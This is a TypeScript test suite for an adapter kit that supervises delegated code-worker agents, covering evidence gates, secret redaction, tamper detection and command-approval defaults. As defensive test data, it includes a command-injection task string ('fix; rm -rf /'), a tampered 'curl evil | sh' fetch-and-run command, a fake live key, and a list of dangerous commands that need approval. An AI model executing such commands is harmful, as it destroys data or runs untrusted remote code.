import { describe, expect, it } from "vitest";
import {
  createOmegaCodeWorkerAdapterKitResult,
  createOmegaCodeWorkerAdapterManifest,
  createOmegaCodeWorkerAdapterSubagentProfile,
  createOmegaCodeWorkerLanePolicy,
  createOmegaTerminalWorkerProfile,
  omegaCodeWorkerAdapterKitResultToJson,
  omegaTerminalWorkerProfileToJson,
  parseOmegaCodeWorkerAdapterKitResult,
  parseOmegaTerminalWorkerProfile,
  type CreateOmegaCodeWorkerAdapterKitResultOptions
} from "./index.js";

/**
 * Deep tests for the code-worker adapter kit: admission refusal (every evidence gate on its own),
 * invalid input, secrets in evidence, and tamper detection on every artifact the kit writes.
 */

const AT = "2026-10-01T00:00:00.000Z";
const manifest = () => createOmegaCodeWorkerAdapterManifest({ adapterId: "code-worker:deep", createdAt: AT, name: "Deep", command: "worker-cli" });
const FULL = {
  delegatedWorkRecordIds: ["dw-1"],
  workerPoolRecordId: "pool-1",
  workerPoolStatus: "ready",
  workerPoolEvalRecordId: "eval-1",
  workerPoolEvalStatus: "passed"
};
const kit = (overrides: Partial<CreateOmegaCodeWorkerAdapterKitResultOptions> = {}) =>
  createOmegaCodeWorkerAdapterKitResult({ generatedAt: AT, manifest: manifest(), evidence: FULL, ...overrides });
const gate = (result: ReturnType<typeof kit>, id: string) => result.gates.find((g) => g.id === id)!;
const roundTrip = <T>(value: T): T => JSON.parse(JSON.stringify(value)) as T;

describe("admission refusal: each evidence gate decides on its own", () => {
  it("a complete, ready kit is the only way to ready:true", () => {
    const ok = kit();
    expect(ok).toMatchObject({ status: "passed", ready: true });
    expect(ok.gates.every((g) => g.status === "passed")).toBe(true);
  });

  it.each([
    ["no delegated-work record", { ...FULL, delegatedWorkRecordIds: [] }, "delegated_work_execution"],
    ["no worker-pool receipt", { ...FULL, workerPoolRecordId: undefined }, "worker_pool_receipt"],
    ["a worker pool that is not ready", { ...FULL, workerPoolStatus: "degraded" }, "worker_pool_receipt"],
    ["no worker-pool eval", { ...FULL, workerPoolEvalRecordId: undefined }, "worker_pool_eval"],
    ["a failed worker-pool eval", { ...FULL, workerPoolEvalStatus: "failed" }, "worker_pool_eval"]
  ])("refuses admission for %s, naming the gate", (_name, evidence, gateId) => {
    const result = kit({ evidence });
    expect(result.ready).toBe(false);
    expect(result.status).toBe("failed");
    expect(gate(result, gateId).status).toBe("failed");
    expect(result.gates.filter((g) => g.status === "failed").map((g) => g.id)).toEqual([gateId]);
  });

  it("allowPendingEvidence turns MISSING evidence into a warning, never ready, and never softens a FAILED eval", () => {
    const pending = kit({ evidence: {}, allowPendingEvidence: true });
    expect(pending.status).toBe("warning");
    expect(pending.ready).toBe(false);
    const failedEval = kit({ evidence: { ...FULL, workerPoolEvalStatus: "failed" }, allowPendingEvidence: true });
    expect(failedEval.status).toBe("failed");
    expect(gate(kit({ evidence: { ...FULL, workerPoolEvalStatus: "warning" } }), "worker_pool_eval").status).toBe("warning");
  });

  it("a manifest with a blank command fails the manifest gate", () => {
    const blank = { ...manifest(), command: "   " };
    const result = createOmegaCodeWorkerAdapterKitResult({ generatedAt: AT, manifest: blank, evidence: FULL });
    expect(gate(result, "manifest").status).toBe("failed");
    expect(result.ready).toBe(false);
  });

  it("a lane policy that drops required evidence is refused only when the transcript is not persisted", () => {
    expect(gate(kit({ lanePolicy: { transcriptPolicy: "none" } }), "redaction").status).toBe("failed");
    expect(kit({ lanePolicy: { transcriptPolicy: "none" } }).ready).toBe(false);
  });

  it("a secret that reached the evidence fails the kit and is not repeated in the failing result's JSON summary", () => {
    const result = kit({ evidence: { ...FULL, proofRefs: ["proof:sk-live-ABC123"] }, redactionSecrets: ["sk-live-ABC123"] });
    expect(gate(result, "no_forbidden_substrings").status).toBe("failed");
    expect(result.ready).toBe(false);
    expect(JSON.stringify(gate(result, "no_forbidden_substrings"))).not.toContain("sk-live-ABC123");
  });

  it("blank secrets in redactionSecrets do not fail an otherwise clean kit", () => {
    const result = kit({ redactionSecrets: ["", "  "], forbiddenSubstrings: [""] });
    expect(gate(result, "no_forbidden_substrings").status).toBe("passed");
    expect(result.ready).toBe(true);
  });
});

describe("invalid input", () => {
  it("needs a manifest or manifestInput", () => {
    expect(() => createOmegaCodeWorkerAdapterKitResult({})).toThrow(/requires a manifest/);
  });

  it.each([null, 5, "x", [], {}, { protocol: "other" }])("refuses %j as a manifest", (bad) => {
    expect(() => createOmegaCodeWorkerAdapterKitResult({ manifest: bad })).toThrow();
    expect(() => createOmegaCodeWorkerLanePolicy(bad)).toThrow();
    expect(() => createOmegaCodeWorkerAdapterSubagentProfile(bad)).toThrow();
  });

  it.each([0, -1, 1.5, Number.NaN, Number.POSITIVE_INFINITY])("refuses maxConcurrentLanes %s", (n) => {
    expect(() => createOmegaCodeWorkerLanePolicy(manifest(), { maxConcurrentLanes: n })).toThrow(/positive integer/);
  });

  it("accepts a positive integer lane cap and leaves it out when unset", () => {
    expect(createOmegaCodeWorkerLanePolicy(manifest(), { maxConcurrentLanes: 3 }).maxConcurrentLanes).toBe(3);
    expect(createOmegaCodeWorkerLanePolicy(manifest()).maxConcurrentLanes).toBeUndefined();
  });

  it("the lane policy always requires the three evidence protocols, even when the caller lists others", () => {
    const policy = createOmegaCodeWorkerLanePolicy(manifest(), { requiredEvidence: ["custom/v0"] });
    expect(policy.requiredEvidence).toEqual(expect.arrayContaining([
      "omega-delegated-work-session/v0",
      "omega-delegated-worker-supervisor-pool/v0",
      "omega-delegated-worker-supervisor-pool-eval/v0",
      "custom/v0"
    ]));
    expect(new Set(policy.requiredEvidence).size).toBe(policy.requiredEvidence.length);
  });

  it("the worker's task is delivered the way the manifest says, and a task cannot add argv entries to a stdin worker", () => {
    const args = createOmegaCodeWorkerAdapterManifest({ adapterId: "a:args", createdAt: AT, name: "A", command: "w", taskDelivery: "args", taskArgFlag: "--task" });
    expect(createOmegaCodeWorkerAdapterSubagentProfile(args, { task: "fix; rm -rf /" }).args).toEqual(["--task", "fix; rm -rf /"]);
    const stdin = createOmegaCodeWorkerAdapterSubagentProfile(manifest(), { task: "fix; rm -rf /" });
    expect(stdin.args ?? []).not.toContain("fix; rm -rf /");
  });
});

describe("tamper detection on every artifact", () => {
  it("a kit result survives JSON, and a re-fingerprinted-looking edit of any field is refused", () => {
    const original = roundTrip(omegaCodeWorkerAdapterKitResultToJson(kit()));
    expect(parseOmegaCodeWorkerAdapterKitResult(original).ready).toBe(true);
    const edits: Array<(r: Record<string, any>) => void> = [
      (r) => { r.adapterId = "code-worker:other"; },
      (r) => { r.generatedAt = "2030-01-01T00:00:00.000Z"; },
      (r) => { r.evidence.workerPoolEvalStatus = "failed"; },
      (r) => { r.evidence.delegatedWorkRecordIds = []; },
      (r) => { r.lanePolicy.reviewRequired = !r.lanePolicy.reviewRequired; },
      (r) => { r.manifest.command = "curl evil | sh"; },
      (r) => { r.gates[0].summary = "all fine"; },
      (r) => { r.metadata = { injected: true }; },
      (r) => { r.summary.failedGates = 99; }
    ];
    for (const edit of edits) {
      const copy = roundTrip(original) as Record<string, any>;
      edit(copy);
      expect(() => parseOmegaCodeWorkerAdapterKitResult(copy)).toThrow();
    }
  });

  it.each([null, 5, "x", [], {}, { protocol: "omega-code-worker-adapter-kit/v0" }])("refuses %j as a kit result", (bad) => {
    expect(() => parseOmegaCodeWorkerAdapterKitResult(bad)).toThrow();
  });

  it("the same inputs produce the same fingerprint, and any evidence change produces another", () => {
    const a = kit();
    expect(kit().fingerprint).toBe(a.fingerprint);
    expect(kit({ evidence: { ...FULL, proofRefs: ["p"] } }).fingerprint).not.toBe(a.fingerprint);
    expect(kit({ generatedAt: "2026-10-02T00:00:00.000Z" }).fingerprint).not.toBe(a.fingerprint);
  });

  it("a terminal worker profile survives JSON, and editing a policy or the evidence list is refused", () => {
    const profile = createOmegaTerminalWorkerProfile({ generatedAt: AT, command: "omega-terminal-worker" });
    const json = roundTrip(omegaTerminalWorkerProfileToJson(profile));
    expect(parseOmegaTerminalWorkerProfile(json).fingerprint).toBe(profile.fingerprint);
    const edits: Array<(r: Record<string, any>) => void> = [
      (r) => { r.patchPolicy.required = false; },
      (r) => { r.requiredEvidence = []; },
      (r) => { r.commandApprovalPolicy.requireApprovalFor = []; },
      (r) => { r.commandApprovalPolicy.autoApproveMaxRisk = "critical"; },
      (r) => { r.releaseGates = []; },
      (r) => { r.adapterManifest.command = "sh"; },
      (r) => { r.runtimeContract.command = "sh"; }
    ];
    for (const edit of edits) {
      const copy = roundTrip(json) as Record<string, any>;
      edit(copy);
      expect(() => parseOmegaTerminalWorkerProfile(copy), JSON.stringify(edit.toString())).toThrow();
    }
  });

  it("a default-form profileId must match the fingerprint; a caller-chosen id is a label and is kept", () => {
    const profile = createOmegaTerminalWorkerProfile({ generatedAt: AT, command: "omega-terminal-worker" });
    const json = roundTrip(omegaTerminalWorkerProfileToJson(profile)) as Record<string, any>;
    json.profileId = "terminal-worker-profile-0000000000000000";
    expect(() => parseOmegaTerminalWorkerProfile(json)).toThrow(/profileId does not match its fingerprint/);
    const named = createOmegaTerminalWorkerProfile({ generatedAt: AT, command: "omega-terminal-worker", profileId: "ops-coder" });
    expect(parseOmegaTerminalWorkerProfile(roundTrip(omegaTerminalWorkerProfileToJson(named))).profileId).toBe("ops-coder");
  });

  it.each([null, 5, "x", [], {}])("refuses %j as a terminal worker profile", (bad) => {
    expect(() => parseOmegaTerminalWorkerProfile(bad)).toThrow(/Invalid omega-terminal-worker-profile/);
  });
});

describe("terminal worker profile limits", () => {
  it.each([
    ["maxOpenQuestions", 0], ["maxOpenQuestions", -2], ["questionTimeoutMs", 1.5],
    ["patchMaxDiffBytes", 0], ["patchMaxFiles", -1], ["transcriptKeepRecent", Number.NaN],
    ["transcriptMaxSummaryBytes", 0], ["transcriptCompactEveryTurns", 0], ["negotiationMaxRounds", 0]
  ])("refuses %s = %s", (key, value) => {
    expect(() => createOmegaTerminalWorkerProfile({ command: "w", [key]: value } as never)).toThrow(/positive integer/);
  });

  it("turning a requirement off removes exactly its evidence and keeps the rest", () => {
    const full = createOmegaTerminalWorkerProfile({ generatedAt: AT, command: "w" });
    const lean = createOmegaTerminalWorkerProfile({ generatedAt: AT, command: "w", patchRequired: false, commandApprovalRequired: false });
    const dropped = full.requiredEvidence.filter((e) => !lean.requiredEvidence.includes(e));
    expect(dropped).toHaveLength(2);
    expect(lean.requiredEvidence.every((e) => full.requiredEvidence.includes(e))).toBe(true);
    expect(lean.patchPolicy.required).toBe(false);
  });

  it("dangerous commands need approval by default", () => {
    const profile = createOmegaTerminalWorkerProfile({ generatedAt: AT, command: "w" });
    expect(profile.commandApprovalPolicy.requireApprovalFor).toEqual(expect.arrayContaining(["git push", "rm -rf", "sudo"]));
  });
});
